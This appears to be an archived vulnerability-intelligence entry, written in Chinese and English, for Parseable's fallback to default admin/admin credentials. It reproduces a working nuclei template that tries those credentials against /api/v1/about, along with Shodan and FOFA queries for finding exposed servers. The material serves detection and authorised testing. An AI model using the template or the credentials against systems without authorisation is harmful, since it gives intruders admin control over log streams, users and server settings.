---
title: 'parseable-default-login: Parseable - Default Login'
cve: ''
severity: 高危
type: ''
vendor: parseablehq
product: parseable
published: '2026-12-04'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/parseable/parseable-default-login.yaml
biupoc_url: https://poc.biu.life/ti/yQhiT1BDadLJzo3yolSCbDYL0PVbO_w6VTvOqYhOiA_K5gazCZCoXuF8y0Fth5eqj7nbLOX-5SnNuaqfAQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/parseable/parseable-default-login.yaml
---

# parseable-default-login: Parseable - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yQhiT1BDadLJzo3yolSCbDYL0PVbO_w6VTvOqYhOiA_K5gazCZCoXuF8y0Fth5eqj7nbLOX-5SnNuaqfAQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：parseable
- **收录日期**：2026-12-04
- **PoC 状态**：Public

## 描述

Parseable contains a default login caused by the server falling back to the built-in super-admin credentials admin/admin when P_USERNAME and P_PASSWORD are not set, letting remote attackers read and delete log streams and manage users, roles and server settings.

## PoC

```yaml
id: parseable-default-login

info:
  name: Parseable - Default Login
  author: s4e-io
  severity: high
  description: |
    Parseable contains a default login caused by the server falling back to the built-in super-admin credentials admin/admin when P_USERNAME and P_PASSWORD are not set, letting remote attackers read and delete log streams and manage users, roles and server settings.
  reference:
    - https://github.com/parseablehq/parseable/blob/v2.8.0/src/cli.rs
    - https://github.com/parseablehq/parseable/blob/v2.8.0/README.md
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 1
    vendor: parseablehq
    product: parseable
    shodan-query: http.title:"Parseable"
    fofa-query: title="Parseable" || body="Parseable Log Storage"
  tags: parseable,default-login

variables:
  username: "admin"
  password: "admin"

http:
  - raw:
      - |
        GET /api/v1/about HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    host-redirects: true
    max-redirects: 2

    matchers:
      - type: dsl
        dsl:
          - 'regex("\"deploymentId\"\\s*:\\s*\"", body)'
          - 'contains_all(body, "\"uiVersion\"", "\"grpcPort\"")'
          - 'contains(content_type, "json")'
          - 'status_code == 200'
        condition: and

    extractors:
      - type: json
        part: body
        json:
          - '.version'
# digest: 490a0046304402206dfa2ce513a428b5032fc9ac999e9c463160c46eec7475314a3805b03bb7ada902200cd4cec1d7c6b5596b4d702185aefbcfb40db59e35a7630876a9b157a0bc04de:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_parseable-default-login-parseable-default-login.yaml`](../../pocs/2026/2026_parseable-default-login-parseable-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/parseable/parseable-default-login.yaml
